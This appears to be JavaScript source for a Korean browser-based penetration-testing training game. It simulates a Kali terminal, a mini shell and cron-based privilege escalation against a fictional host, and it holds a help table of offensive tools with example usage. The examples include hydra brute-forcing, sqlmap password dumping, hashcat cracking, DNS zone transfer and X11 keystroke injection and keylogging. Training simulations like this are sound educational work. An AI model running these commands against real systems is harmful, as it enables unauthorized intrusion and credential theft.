    c.font = '22px serif'; c.fillText(ic[0], ix, iy + 20);
    c.fillStyle = '#c0caf5'; c.font = '9px monospace'; c.fillText(ic[1], ix - 6, iy + 36); c.fillStyle = '#a9b1d6';
  });
  // 하단 독바
  c.fillStyle = 'rgba(22,22,30,.9)'; c.beginPath(); c.roundRect(W / 2 - 80, H - 36, 160, 30, 12); c.fill();
  c.font = '16px serif';
  ['📁', '🌐', '💻', '⚙️'].forEach((ic, i) => c.fillText(ic, W / 2 - 60 + i * 40, H - 14));
  return cv.toDataURL('image/png');
}

// 터미널
function edu(msg) { return M && M.diff && M.diff.guide ? msg : ''; }
function syncChips() { const show = M && M.diff && M.diff.guide; byId('chips').classList.toggle('hide', !show); byId('hintBtn').hidden = !show; }
function line(s, cls) { return `<span class="${cls || ''}">${s}</span>\n`; }
function kaliPath(user, pwd) { if (user === 'root' && pwd === '/root') return '~'; if (pwd === '/home/' + user) return '~'; return pwd; }
function setPrompt() {
  if (M.phase === 'ext') {
    if (M.mongoMode) {
      byId('tpromptTop').innerHTML = ''; byId('tprompt').innerHTML = '<span class="pg">&gt;</span> ';
      byId('termTitle').textContent = 'mongo: ubuntu-arena'; return;
    }
    if (M.ftpMode) {
      byId('tpromptTop').innerHTML = ''; byId('tprompt').innerHTML = '<span class="pg">ftp&gt;</span> ';
      byId('termTitle').textContent = 'ftp: ubuntu-arena'; return;
    }
    if (M.smtpMode) {
      byId('tpromptTop').innerHTML = ''; byId('tprompt').innerHTML = '<span class="pg">smtp&gt;</span> ';
      byId('termTitle').textContent = 'smtp: ubuntu-arena'; return;
    }
    if (M.mysqlMode) {
      byId('tpromptTop').innerHTML = ''; byId('tprompt').innerHTML = '<span class="pg">MySQL [' + (M.dbUseShop ? 'shop_db' : 'none') + ']&gt;</span> ';
      byId('termTitle').textContent = 'mysql: ubuntu-arena (10.66.3.77)'; return;
    }
    const top = '<span class="pg">┌──(</span><span class="pb b">kali㉿kali</span><span class="pg">)-[</span><span class="b">~</span><span class="pg">]</span>';
    const bot = '<span class="pg">└─</span><span class="pb b">$</span> ';
    byId('tpromptTop').innerHTML = top; byId('tprompt').innerHTML = bot;
    byId('termTitle').textContent = 'kali: ~'; return;
  }
  if (M.mysqlMode) {
    byId('tpromptTop').innerHTML = ''; byId('tprompt').innerHTML = '<span class="pg">mysql&gt;</span> ';
    byId('termTitle').textContent = 'mysql: 127.0.0.1'; return;
  }
  const tag = M.user === 'root' ? '#' : '$'; const hn = M.hostname || 'ubuntu-arena';
  const p = kaliPath(M.user, M.pwd);
  const top = `<span class="pg">┌──(</span><span class="pb b">${esc(M.user)}㉿${esc(hn)}</span><span class="pg">)-[</span><span class="b">${esc(p)}</span><span class="pg">]</span>`;
  const bot = `<span class="pg">└─</span><span class="${M.user === 'root' ? 'pr' : 'pb'} b">${tag}</span> `;
  byId('tpromptTop').innerHTML = top; byId('tprompt').innerHTML = bot;
  byId('termTitle').textContent = `${M.user}@${hn}: ${p}`;
}
function promptHtml() { return (byId('tpromptTop').innerHTML || '') + '\n' + (byId('tprompt').innerHTML || '<span class="p">$ </span>'); }
function colorize(h) {
  const kept = []; const ph = i => `\x00${i}\x00`;
  const keep = m => { const i = kept.length; kept.push(m); return ph(i); };
  h = h.replace(/https?:\/\/[\w.\-\/\?=&amp;:@%#+]+/g, m => keep(`<span class="tu">${m}</span>`));
  h = h.replace(/CVE-\d{4}-\d{4,}/g, m => keep(`<span class="tc">${m}</span>`));
  h = h.replace(/\b(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\b/g, m => keep(`<span class="ti">${m}</span>`));
  h = h.replace(/\b\d{1,5}\s*\/(tcp|udp)\b/g, m => keep(`<span class="tp">${m}</span>`));
  h = h.replace(/(\/[\w.\-]+){2,}/g, m => keep(`<span class="tf">${m}</span>`));
  h = h.replace(/\b(open)\b/g, m => keep(`<span class="to">${m}</span>`));
  h = h.replace(/\b(filtered)\b/g, m => keep(`<span class="tfi">${m}</span>`));
  h = h.replace(/\b(closed)\b/g, m => keep(`<span class="tcl">${m}</span>`));
  h = h.replace(/^(Starting Nmap.*|Nmap done.*|Service detection.*|PORT\s.*|Exploit Title.*|-{10,}.*)$/gm, m => keep(`<span class="th">${m}</span>`));
  h = h.replace(/\[[\+\*✓]\]/g, m => keep(`<span class="tg">${m}</span>`));
  h = h.replace(/\[\-✗\]/g, m => keep(`<span class="te">${m}</span>`));
  h = h.replace(/\[!\]/g, m => keep(`<span class="tw">${m}</span>`));
  h = h.replace(/\b(root|admin|sudo|SUID|flag|FLAG)\b/g, m => keep(`<span class="tk">${m}</span>`));
  h = h.replace(/\b[0-9a-f]{32,}\b/g, m => keep(`<span class="td">${m}</span>`));
  h = h.replace(/\$[0-9a-z]\$[^\s:]{20,}/gi, m => keep(`<span class="td">${m}</span>`));
  for (let i = 0; i < kept.length; i++) h = h.replace(ph(i), kept[i]);
  return h;
}
let _tcap = null; // 파이프 캡처 버퍼(배열) — 활성 시 tprint가 DOM 대신 여기에 적재
function tprint(s, cls) { if (_tcap) { _tcap.push(s == null ? '' : String(s)); return; } const o = byId('tout'); const h = colorize(esc(s)); o.innerHTML += (cls ? `<span class="${cls}">${h}</span>\n` : h + '\n'); o.scrollTop = o.scrollHeight; }
/* ───────── 프리폼 셸: 파이프 · 변수 · for 루프 (시뮬레이션) ───────── */
const SH_MAX_LINES = 2000, SH_MAX_STAGES = 6, SH_MAX_LOOP = 100, SH_FILTERS = ['cat', 'grep', 'head', 'tail', 'wc', 'cut', 'sort', 'uniq', 'tr'];
// 따옴표('..' "..")·괄호(()) 안을 보존하며 sep 문자들로 최상위 분할
function shSplitTop(s, seps) {
  const out = []; let cur = '', q = null, depth = 0;
  for (let i = 0; i < s.length; i++) {
    const ch = s[i];
    if (q) { cur += ch; if (ch === q) q = null; continue; }
    if (ch === "'" || ch === '"') { q = ch; cur += ch; continue; }
    if (ch === '(') { depth++; cur += ch; continue; }
    if (ch === ')') { if (depth) depth--; cur += ch; continue; }
    if (depth === 0 && seps.indexOf(ch) >= 0) { out.push(cur); cur = ''; continue; }
    cur += ch;
  }
  out.push(cur); return out;
}
function shTopTokens(s) { return shSplitTop(s, ' \t').map(x => x.trim()).filter(Boolean); }
function shStripQ(t) { t = String(t).trim(); if (t.length >= 2 && ((t[0] === '"' && t[t.length - 1] === '"') || (t[0] === "'" && t[t.length - 1] === "'"))) return t.slice(1, -1); return t; }
// 변수 확장 — 정의된 변수만 치환(미정의 $이름/‘$6$’ 같은 해시·페이로드는 원문 유지). 작은따옴표 안은 그대로.
function shExpandVars(s) {
  if (!M.vars) return s;
  let out = '', q = null;
  for (let i = 0; i < s.length; i++) {
    const ch = s[i];
    if (q === "'") { out += ch; if (ch === "'") q = null; continue; }
    if (ch === "'" && !q) { q = "'"; out += ch; continue; }
    if (ch === '"') { q = q === '"' ? null : '"'; out += ch; continue; }
    if (ch === '$') {
      const m = s.slice(i).match(/^\$\{([A-Za-z_]\w*)\}/) || s.slice(i).match(/^\$([A-Za-z_]\w*)/);
      if (m && Object.prototype.hasOwnProperty.call(M.vars, m[1])) { out += M.vars[m[1]]; i += m[0].length - 1; continue; }
    }
    out += ch;
  }
  return out;
}
// 명령 치환 $(...) · `...` — 따옴표 밖에서만(따옴표 안 URL 등 페이로드 보호). 결과는 공백으로 합침.
function shExpandSubst(s, depth) {
  if (depth > 4) return s;
  let out = '', i = 0, q = null;
  while (i < s.length) {
    const ch = s[i];
    if (q) { out += ch; if (ch === q) q = null; i++; continue; }
    if (ch === "'" || ch === '"') { q = ch; out += ch; i++; continue; }
    if (ch === '$' && s[i + 1] === '(') { let j = i + 2, d = 1; for (; j < s.length && d > 0; j++) { if (s[j] === '(') d++; else if (s[j] === ')') d--; } out += shRunCaptured(shExpandSubst(s.slice(i + 2, j - 1), depth + 1)).join(' ').trim(); i = j; continue; }
    if (ch === '`') { let j = i + 1; while (j < s.length && s[j] !== '`') j++; out += shRunCaptured(shExpandSubst(s.slice(i + 1, j), depth + 1)).join(' ').trim(); i = j + 1; continue; }
    out += ch; i++;
  }
  return out;
}
// 한 명령을 출력 캡처 모드로 실행 → 평문 라인 배열
function shRunCaptured(cmd) {
  const prev = _tcap; _tcap = [];
  try { shDispatch(cmd); } catch (e) { _tcap.push('sh: ' + ((e && e.message) || 'error')); }
  const buf = _tcap; _tcap = prev;
  const lines = []; buf.forEach(s => String(s).split('\n').forEach(x => lines.push(x)));
  return lines.slice(0, SH_MAX_LINES);
}
function shDispatch(cmd) { if (M.phase === 'ext') execExt(cmd); else exec(cmd); }
// ── 순수 필터 함수들(라인 배열 → 라인 배열) ──
function shGrep(lines, toks) {
  let i = false, v = false; const pats = [];
  toks.forEach(t => { if (t === '-i') i = true; else if (t === '-v') v = true; else if (t === '-E' || t === '-e') {} else if (/^-[ivEe]+$/.test(t)) { if (t.includes('i')) i = true; if (t.includes('v')) v = true; } else pats.push(shStripQ(t)); });
  const pat = pats.join(' '); let re = null; try { re = new RegExp(pat, i ? 'i' : ''); } catch (e) { re = null; }
  const test = s => re ? re.test(s) : (i ? s.toLowerCase().indexOf(pat.toLowerCase()) >= 0 : s.indexOf(pat) >= 0);
  return lines.filter(s => v ? !test(s) : test(s));
}
function shHeadTail(lines, toks, head) { let n = 10; for (let k = 0; k < toks.length; k++) { if (toks[k] === '-n' && toks[k + 1] != null) { n = parseInt(toks[k + 1]) || 0; k++; } else { const mm = toks[k].match(/^-(\d+)$/); if (mm) n = parseInt(mm[1]); } } n = Math.max(0, n); return head ? lines.slice(0, n) : lines.slice(Math.max(0, lines.length - n)); }
function shWc(lines, toks) { const lmode = toks.includes('-l'), wmode = toks.includes('-w'), cmode = toks.includes('-c'); if (lmode && !wmode && !cmode) return [String(lines.length)]; const words = lines.reduce((a, s) => a + (s.trim() ? s.trim().split(/\s+/).length : 0), 0); const chars = lines.reduce((a, s) => a + s.length + 1, 0); if (wmode && !lmode && !cmode) return [String(words)]; if (cmode && !lmode && !wmode) return [String(chars)]; return [`${lines.length} ${words} ${chars}`]; }
function shCut(lines, toks) { let d = '\t', fields = null; for (let k = 0; k < toks.length; k++) { if (toks[k] === '-d' && toks[k + 1] != null) { d = shStripQ(toks[k + 1]); k++; } else if (toks[k].indexOf('-d') === 0 && toks[k].length > 2) d = shStripQ(toks[k].slice(2)); else if (toks[k] === '-f' && toks[k + 1] != null) { fields = toks[k + 1]; k++; } else if (toks[k].indexOf('-f') === 0 && toks[k].length > 2) fields = toks[k].slice(2); } if (fields == null) return lines; const idxs = []; String(fields).split(',').forEach(p => { const r = p.match(/^(\d+)-(\d+)$/); if (r) { for (let x = +r[1]; x <= +r[2]; x++) idxs.push(x); } else if (/^\d+$/.test(p)) idxs.push(+p); }); return lines.map(s => { const parts = s.split(d); return idxs.map(n => parts[n - 1] != null ? parts[n - 1] : '').join(d); }); }
function shSort(lines, toks) { const r = toks.includes('-r'), num = toks.includes('-n'); const a = lines.slice(); a.sort((x, y) => num ? (parseFloat(x) || 0) - (parseFloat(y) || 0) : (x < y ? -1 : x > y ? 1 : 0)); if (r) a.reverse(); return a; }
function shUniq(lines, toks) { const c = toks.includes('-c'); const out = []; for (const s of lines) { if (out.length && out[out.length - 1].v === s) out[out.length - 1].n++; else out.push({ v: s, n: 1 }); } return out.map(o => c ? `${String(o.n).padStart(4, ' ')} ${o.v}` : o.v); }
function shTr(lines, toks) { const a = toks.filter(t => !/^-/.test(t)).map(shStripQ); if (a.length < 2) return lines; const expand = z => { let o = ''; for (let k = 0; k < z.length; k++) { if (z[k + 1] === '-' && z[k + 2]) { for (let cc = z.charCodeAt(k); cc <= z.charCodeAt(k + 2); cc++) o += String.fromCharCode(cc); k += 2; } else o += z[k]; } return o; }; const from = expand(a[0]), to = expand(a[1]); return lines.map(s => s.replace(/[\s\S]/g, ch => { const idx = from.indexOf(ch); return idx >= 0 ? (to[idx] != null ? to[idx] : to[to.length - 1]) : ch; })); }
function shFilter(name, argToks, lines) {
  switch (name) {
    case 'cat': return lines;
    case 'grep': return shGrep(lines, argToks);
    case 'head': return shHeadTail(lines, argToks, true);
    case 'tail': return shHeadTail(lines, argToks, false);
    case 'wc': return shWc(lines, argToks);
    case 'cut': return shCut(lines, argToks);
    case 'sort': return shSort(lines, argToks);
    case 'uniq': return shUniq(lines, argToks);
    case 'tr': return shTr(lines, argToks);
    default: return null;
  }
}
// 한 세그먼트 실행: 변수 대입 / 파이프 / 단일 명령
function shRunSegment(seg) {
  seg = seg.trim(); if (!seg) return;
  const am = seg.match(/^([A-Za-z_]\w*)=([\s\S]*)$/);
  if (am && shTopTokens(am[2]).length <= 1) { // 순수 대입(VAR=val, VAR=$(...), VAR="a b") — 뒤에 명령 없음
    M.vars = M.vars || {}; M.vars[am[1]] = shStripQ(shExpandVars(shExpandSubst(am[2], 0)).trim()); return;
  }
  const line = shExpandVars(shExpandSubst(seg, 0));
  const stages = shSplitTop(line, '|').map(s => s.trim());
  if (stages.length === 1) { shDispatch(stages[0]); return; } // 파이프 없음 — 평소대로 DOM 출력
  if (stages.some(s => !s)) { tprint('sh: 파이프 구문 오류(빈 단계)', 'e'); return; }
  if (stages.length > SH_MAX_STAGES) { tprint(`sh: 파이프 단계가 너무 많아요(최대 ${SH_MAX_STAGES})`, 'e'); return; }
  let lines = shRunCaptured(stages[0]);
  if (M.pwMode || M.won || M.lost) { if (lines.length) tprint(lines.join('\n')); return; }
  for (let k = 1; k < stages.length; k++) {
    const ft = shTopTokens(stages[k]); const fname = (ft[0] || '').replace(/^\/(usr\/(local\/)?)?bin\//, '');
    const res = shFilter(fname, ft.slice(1), lines);
    if (res === null) { tprint(`sh: ${fname || stages[k]}: 파이프에서 지원하지 않는 필터예요(grep·head·tail·wc·cut·sort·uniq·tr·cat)`, 'e'); return; }
    lines = res.slice(0, SH_MAX_LINES);
  }
  if (lines.length) tprint(lines.join('\n'));
}
// for VAR in 목록; do 본문; done
function shRunFor(line) {
  const m = line.match(/^for\s+([A-Za-z_]\w*)\s+in\s+([\s\S]+?)\s*;?\s*do\s+([\s\S]+?)\s*;?\s*done\s*$/i);
  if (!m) return false;
  const vn = m[1]; const items = shTopTokens(shExpandVars(shExpandSubst(m[2], 0))).map(shStripQ); const body = m[3].trim();
  M.vars = M.vars || {};
  const n = Math.min(items.length, SH_MAX_LOOP);
  if (items.length > SH_MAX_LOOP) tprint(`sh: 반복이 많아 ${SH_MAX_LOOP}회로 제한했어요`, 'e');
  for (let k = 0; k < n; k++) {
    if (M.pwMode || M.won || M.lost) break;
    M.vars[vn] = items[k];
    shSplitTop(body, ';').map(s => s.trim()).filter(Boolean).forEach(seg => { if (!(M.pwMode || M.won || M.lost)) shRunSegment(seg); });
  }
  return true;
}
function shRun(line) {
  const t = line.trim();
  if (/^for\s+[A-Za-z_]\w*\s+in\s+/i.test(t)) { if (shRunFor(t)) return; }
  shRunSegment(t);
}
// 터치 기기(모바일): 자동 포커스는 가상 키보드를 바로 띄워 화면을 덮으므로, 사용자가 입력창을 직접 누를 때만 키보드가 뜨게 한다.
const COARSE = (() => { try { return (window.matchMedia && window.matchMedia('(pointer:coarse)').matches) || ('ontouchstart' in window); } catch (e) { return false; } })();
function focusTin() { if (!COARSE) { try { byId('tin').focus(); } catch (e) {} } }
function typeCmd(s) { if (!M || M.def.side !== 'red' || M.pwMode) return; openWin('winTerm'); const t = byId('tin'); t.value = s; if (!COARSE) t.focus(); SFX.blip(); }
function runCmd(raw) {
  const cmd = raw.trim(); if (!cmd) return; funnelFirst('cmd'); M.hist.push(cmd); (M.histT || (M.histT = [])).push(elapsedMs()); M.hi = M.hist.length; M.cmds++;
  byId('tout').innerHTML += promptHtml() + ' ' + colorize(esc(cmd)) + '\n';
  try { shRun(cmd); } catch (e) { _tcap = null; tprint('sh: ' + ((e && e.message) || '구문 오류'), 'e'); }
  const o = byId('tout'); o.scrollTop = o.scrollHeight;
  saveRun();
  const title = M.def.title;   // 결과가 다 찍힌 뒤 한 장(일부 명령은 출력이 조금 늦게 붙는다)
  setTimeout(() => { if (M && renderer) SSKit.hl.capture(() => { renderer.render(scene, camera); return byId('stage'); }, (g, w, h) => drawCardOverlay(g, w, h, title)); }, 450);
}
function makeNode(c, arg, dir) { // touch / mkdir
  if (!arg) return tprint(`${c}: 이름을 적어주세요 (예: ${c} ${dir ? 'work' : 'memo.txt'})`, 'e');
  const p = abspath(arg), [dp, nm] = parentOf(p), dn = resolve(dp), cur = resolve(p);
  if (!nm || !dn || dn.t !== 'd') return tprint(`${c}: ${arg}: 그런 디렉터리가 없습니다`, 'e');
  if (cur) return dir ? tprint(`mkdir: ${arg}: 이미 있습니다`, 'e') : undefined; // touch는 있으면 조용히 통과
  if (!canWrite(dp, dn)) { tprint(`${c}: ${arg}: 허가 거부 (permission denied) — 지금은 ${M.user}`, 'e'); return noise(4); }
  dn.children[nm] = dir ? { t: 'd', own: M.user, mine: 1, children: {} } : { t: 'f', own: M.user, read: 'all', mine: 1, content: '' };
  refreshFiles();
}
function writeFile(arg, txt, append) { // echo 글 > 파일
  if (!arg) return tprint('echo: 저장할 파일 이름을 적어주세요', 'e');
  const p = abspath(arg), [dp, nm] = parentOf(p), dn = resolve(dp), cur = resolve(p);
  if (!nm || !dn || dn.t !== 'd') return tprint(`echo: ${arg}: 그런 디렉터리가 없습니다`, 'e');
  if (cur && cur.t === 'd') return tprint(`echo: ${arg}: 디렉터리입니다`, 'e');
  if (cur && !cur.mine && !cur.writable) return tprint(`echo: ${arg}: 훈련 보호 — 원래 있던 파일은 바꿀 수 없어요`, 'w');
  if (!cur && !canWrite(dp, dn)) { tprint(`echo: ${arg}: 허가 거부 (permission denied) — 지금은 ${M.user}`, 'e'); return noise(4); }
  if (cur) cur.content = append && cur.content ? cur.content + '\n' + txt : txt;
  else dn.children[nm] = { t: 'f', own: M.user, read: 'all', mine: 1, content: txt };
  refreshFiles();
  if (p.endsWith('/cleanup.sh') && txt.includes('flag')) {
    tprint('⏳ cron이 cleanup.sh 를 실행 중…', 'w');
    later(() => { if (!M || M.won || M.lost) return; const tmp = resolve('/tmp'); if (tmp && tmp.t === 'd') { tmp.children['flag.txt'] = { t: 'f', own: 'root', read: 'all', content: 'FLAG{cr0n_j0b_pwn3d}' }; tprint('✓ cron 실행 완료 — /tmp/flag.txt 생성됨', 'g'); refreshFiles(); } }, 1500);
  }
  if (p.endsWith('/rootrun.sh') && txt.toLowerCase().includes('chmod') && txt.includes('shadow')) {
    tprint('⏳ cron이 rootrun.sh 를 실행 중…', 'w');
    later(() => { if (!M || M.won || M.lost) return; const shadow = resolve('/etc/shadow'); if (shadow) { shadow.read = 'all'; const us = Object.keys(M.def.users); shadow.content = 'root:$6$rOOtsalt$Kq7xL2J8b4N9Gh5Rm3dPv1:19500:0:99999:7:::\n' + us.map(u => u + ':$6$...(hash):19500:0:99999:7:::').join('\n') + '\nbackup:!:19500::::::\ndeploy:!:19500::::::'; M.cronPersistDone = true; tprint('✓ cron 실행 완료 — /etc/shadow 의 권한이 777로 변경되었습니다', 'g'); refreshFiles(); } }, 2000);
  }
  if (p.endsWith('/rootrun.sh') && txt.includes('flag')) {
    tprint('⏳ cron이 rootrun.sh 를 실행 중…', 'w');
    later(() => { if (!M || M.won || M.lost) return; const tmp = resolve('/tmp'); if (tmp && tmp.t === 'd') { tmp.children['flag.txt'] = { t: 'f', own: 'root', read: 'all', content: 'FLAG{cr0n_p3rsist_pwn3d}' }; tprint('✓ cron 실행 완료 — /tmp/flag.txt 생성됨', 'g'); refreshFiles(); } }, 1500);
  }
}
const CMD_HELP = {
  nmap:     'nmap [옵션] <대상>\n  -p <포트>          스캔할 포트 (예: -p 22,80,443)\n  --script <이름>    NSE 스크립트 (예: --script=x11-access)\n  예: nmap ubuntu-arena\n      nmap -p 6000 --script=x11-access ubuntu-arena',
  curl:     'curl [옵션] <URL>\n  -d "<데이터>"      POST 데이터 전송\n  -X <메서드>        HTTP 메서드 지정\n  -H "<헤더>"        커스텀 헤더\n  예: curl http://ubuntu-arena/\n      curl -d "user=admin&pass=x" http://ubuntu-arena/login',
  dirb:     'dirb <URL> [wordlist]\n  웹 서버 디렉터리 브루트포스 스캐너\n  예: dirb http://ubuntu-arena/',
  nikto:    'nikto -h <대상>\n  웹 서버 취약점 스캐너\n  예: nikto -h ubuntu-arena',
  skipfish: 'skipfish -o <출력디렉터리> <URL>\n  Google 웹 애플리케이션 보안 스캐너\n  -o     결과 HTML 보고서 출력 디렉터리\n  -W     사용자 사전 파일\n  예: skipfish -o skipfish_res http://ubuntu-arena/',
  msfconsole: 'msfconsole\n  Metasploit Framework 콘솔 실행\n  use <모듈>  — 익스플로잇/페이로드 모듈 선택\n  search <키워드> — 모듈 검색\n  set <옵션> <값> — 옵션 설정\n  exploit / run — 모듈 실행\n  sessions — 활성 세션 목록',
  gobuster: 'gobuster dir -u <URL> -w <wordlist>\n  디렉터리/파일 브루트포스 도구\n  예: gobuster dir -u http://ubuntu-arena/ -w /usr/share/wordlists/common.txt',
  whois:    'whois <도메인/IP>\n  도메인 등록 정보 조회\n  예: whois ubuntu-arena',
  dig:      'dig [axfr] [@네임서버] <도메인>\n  DNS 레코드 조회 / Zone Transfer\n  axfr     전체 Zone 전송 요청\n  @ns      대상 네임서버 지정\n  예: dig ubuntu-arena\n      dig axfr @ns1.target.local target.local',
  hydra:    'hydra -l <user> -P <wordlist> <프로토콜>://<대상>\n  네트워크 로그인 브루트포스\n  -l <user>    사용자명\n  -P <file>    비밀번호 목록\n  예: hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://ubuntu-arena',
  ssh:      'ssh <user>@<host>\n  Secure Shell 원격 접속\n  예: ssh ops@ubuntu-arena',
  ping:     'ping [-c <횟수>] <대상>\n  ICMP 에코 요청으로 호스트 생존 확인\n  예: ping ubuntu-arena',
  traceroute:'traceroute <대상>\n  네트워크 경로 추적\n  예: traceroute ubuntu-arena',
  hping3:   'hping3 -S -p <포트> [-c <횟수>] <대상>\n  TCP/UDP/ICMP 패킷 조작 도구\n  -S     SYN 플래그\n  -p     대상 포트\n  예: hping3 -S -p 80 ubuntu-arena',
  netdiscover:'netdiscover [-r <범위>] [-p]\n  ARP 기반 호스트 발견\n  -r     스캔 범위\n  -p     수동 모드 (ARP 수신만)\n  예: netdiscover -r 10.66.0.0/16',
  masscan:  'masscan <대상> -p<포트범위> [--rate=<속도>]\n  고속 포트 스캐너\n  예: masscan ubuntu-arena -p0-65535 --rate=1000',
  sslscan:  'sslscan <대상>\n  SSL/TLS 설정 분석\n  예: sslscan ubuntu-arena',
  rpcinfo:  'rpcinfo [-p] <대상>\n  RPC 서비스 목록 조회\n  예: rpcinfo -p ubuntu-arena',
  rusers:   'rusers [대상]\n  원격 로그인 사용자 조회\n  예: rusers ubuntu-arena',
  enum4linux:'enum4linux [-a] <대상>\n  SMB/NetBIOS 열거 도구\n  -a     전체 열거\n  예: enum4linux -a ubuntu-arena',
  showmount:'showmount -e <대상>\n  NFS 공유 목록 조회\n  -e     export 목록\n  예: showmount -e ubuntu-arena',
  mount:    'mount -t nfs <IP>:<경로> <마운트포인트>\n  NFS 공유 마운트\n  예: mount -t nfs 10.66.1.100:/srv/backup /mnt',
  snmpwalk: 'snmpwalk [-v <버전>] [-c <community>] <대상>\n  SNMP OID 트리 순회\n  예: snmpwalk -v2c -c public ubuntu-arena',
  'snmp-check':'snmp-check [-c <community>] [-v <버전>] <대상>\n  SNMP 종합 열거 도구\n  예: snmp-check -c public ubuntu-arena',
  onesixtyone:'onesixtyone [-c <community목록>] <대상>\n  SNMP community string 스캐너\n  예: onesixtyone ubuntu-arena',
  ewok:     'ewok [-c <community>] <대상>\n  SNMP OID 체계적 순회 및 정보 추출\n  예: ewok -c public ubuntu-arena',
  ldapsearch:'ldapsearch [-x] [-H ldap://<대상>] [-b <baseDN>] [필터] [속성]\n  LDAP 디렉터리 검색 (389/tcp)\n  -x     Simple Authentication (익명 바인딩)\n  -H     LDAP URI\n  -b     검색 시작 DN\n  예: ldapsearch -x -H ldap://ubuntu-arena -b "dc=example,dc=local" "(objectClass=person)" uid',
  finger:   'finger [@<대상>] 또는 finger <user>@<대상>\n  원격 사용자 정보 조회 (79/tcp)\n  예: finger @ubuntu-arena',
  rwho:     'rwho\n  LAN 내 로그인 사용자 조회',
  nbtscan:  'nbtscan <대상/범위>\n  NetBIOS 이름 스캐너\n  예: nbtscan 10.66.1.0/24',
  'smtp-user-enum':'smtp-user-enum -M <방법> -U <사용자목록> -t <대상>\n  SMTP 사용자 열거\n  -M     방법 (VRFY|EXPN|RCPT)\n  -U     사용자 목록 파일\n  -t     대상 호스트\n  예: smtp-user-enum -M VRFY -U users.txt -t ubuntu-arena',
  whatweb:  'whatweb <URL>\n  웹 기술 스택 탐지\n  예: whatweb ubuntu-arena',
  wpscan:   'wpscan --url <URL>\n  WordPress 보안 스캐너\n  예: wpscan --url http://ubuntu-arena/',
  sqlmap:   'sqlmap -u <URL> [--dbs] [--tables] [--dump] [--passwords]\n  SQL Injection 자동화 도구\n  --dbs        데이터베이스 목록\n  --tables     테이블 목록\n  --dump       데이터 추출\n  --passwords  DB 계정 해시 덤프 + 사전 공격 자동 크랙(가장 시끄러움)\n  예: sqlmap -u "http://ubuntu-arena/search?q=1" --passwords',
  john:     'john [--wordlist=<파일>] [--format=<형식>] <해시파일>\n  비밀번호 해시 크래커\n  예: john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt',
  hashcat:  'hashcat -m <모드> -a <공격유형> <해시파일> <wordlist>\n  GPU 가속 비밀번호 크래커\n  -m 1800    sha512crypt\n  -a 0       사전 공격\n  예: hashcat -m 1800 -a 0 hash.txt /usr/share/wordlists/rockyou.txt',
  searchsploit:'searchsploit <키워드>\n  Exploit-DB 오프라인 검색\n  예: searchsploit apache 2.4',
  wget:     'wget [-O <출력파일>] <URL>\n  파일 다운로드\n  예: wget http://ubuntu-arena/',
  firefox:  'firefox [URL] (= browser)\n  가상 브라우저로 사이트 정찰\n  페이지를 클릭해 둘러보고 "소스 보기"로 숨은 단서(주석·hidden 필드·API 경로)를 확인\n  예: firefox www.ubuntu-arena.com',
  ftp:      'ftp <대상>\n  FTP 접속 (21/tcp)\n  예: ftp ubuntu-arena',
  mongo:    'mongo --host <대상>\n  MongoDB 클라이언트 (NoSQL)\n  예: mongo --host ubuntu-arena',
  mongosh:  'mongosh --host <대상>\n  MongoDB Shell\n  예: mongosh --host ubuntu-arena',
  nc:       'nc [-zv] <대상> <포트>\n  Netcat — 네트워크 연결/배너 그래빙\n  -z     스캔 모드 (데이터 미전송)\n  -v     상세 출력\n  예: nc -zv ubuntu-arena 22',
  netcat:   'nc [-zv] <대상> <포트>\n  Netcat — nc의 다른 이름\n  예: netcat -zv ubuntu-arena 80',
  ncat:     'ncat [-zv] <대상> <포트>\n  Nmap Netcat — nc의 개선판\n  예: ncat -zv ubuntu-arena 443',
  smbclient:'smbclient -L <대상> [-N]\n  SMB 공유 목록 조회\n  -L     목록 모드\n  -N     인증 없이 접속\n  예: smbclient -L ubuntu-arena -N',
  rsh:      'rsh <대상> <명령>\n  Remote Shell (레거시 — 비암호화)\n  예: rsh ubuntu-arena id',
  rlogin:   'rlogin [-l <user>] <대상>\n  Remote Login (레거시 — 비암호화)\n  예: rlogin -l root ubuntu-arena',
  rexec:    'rexec <대상> <명령>\n  Remote Execution (레거시 — 평문 인증)\n  예: rexec ubuntu-arena id',
  rshx:     'rshx <대상>\n  r-services 신뢰 관계 일괄 스캐너\n  예: rshx ubuntu-arena',
  telnet:   'telnet <대상> [포트]\n  원격 접속 / 배너 그래빙\n  예: telnet ubuntu-arena 25',
  crackmapexec:'crackmapexec <프로토콜> <대상> [-u user -p pass]\n  AD/SMB 횡이동 자동화 (cme 별칭)\n  예: crackmapexec smb ubuntu-arena\n      cme ssh ubuntu-arena -u admin -p pass123',
  cme:      'cme <프로토콜> <대상> [-u user -p pass]\n  crackmapexec 별칭\n  예: cme smb ubuntu-arena',
  tcpdump:  'tcpdump [-i <인터페이스>] [-w <파일>]\n  네트워크 패킷 캡처 (수동 정찰)\n  예: tcpdump -i eth0',
  tshark:   'tshark [-i <인터페이스>] [-r <pcap파일>] [-Y <필터>]\n  Wireshark CLI — 패킷 캡처 및 프로토콜 분석\n  -i     캡처 인터페이스\n  -r     pcap 파일 읽기\n  -Y     디스플레이 필터\n  예: tshark -i eth0\n      tshark -i eth0 -Y "http.cookie"\n      tshark -i eth0 -Y "ftp.response.arg"\n      tshark -r capture.pcap -Y "tcp.port == 80"',
  wireshark:'wireshark [-r <pcap파일>]\n  GUI 패킷 분석기 (훈련 환경에서는 tshark 사용)\n  예: wireshark\n      wireshark -r capture.pcap',
  xwd:      'xwd -root -screen -silent -display <대상>:0 -out <파일>\n  X11 화면 캡처\n  예: xwd -root -screen -silent -display ubuntu-arena:0 -out shot.xwd',
  xdotool:  'DISPLAY=<대상>:0 xdotool key <키입력...>\n  X11 가상 키입력/마우스 전송\n  예: DISPLAY=ubuntu-arena:0 xdotool key c a t space slash e t c slash p a s s w d KP_Enter',
  xev:      'DISPLAY=<대상>:0 xev\n  X11 이벤트 모니터 (키로거)\n  예: DISPLAY=ubuntu-arena:0 xev',
  xspy:     'DISPLAY=<대상>:0 xspy\n  X11 키스트로크 스니퍼\n  예: DISPLAY=ubuntu-arena:0 xspy',
  convert:  'convert <입력파일> <출력파일>\n  ImageMagick 이미지 변환\n  예: convert screenshot.xwd screenshot.jpg',
  feh:      'feh <이미지파일>\n  이미지 뷰어\n  예: feh screenshot.jpg',
  apt:      'apt install <패키지>\n  패키지 설치\n  예: apt install imagemagick',
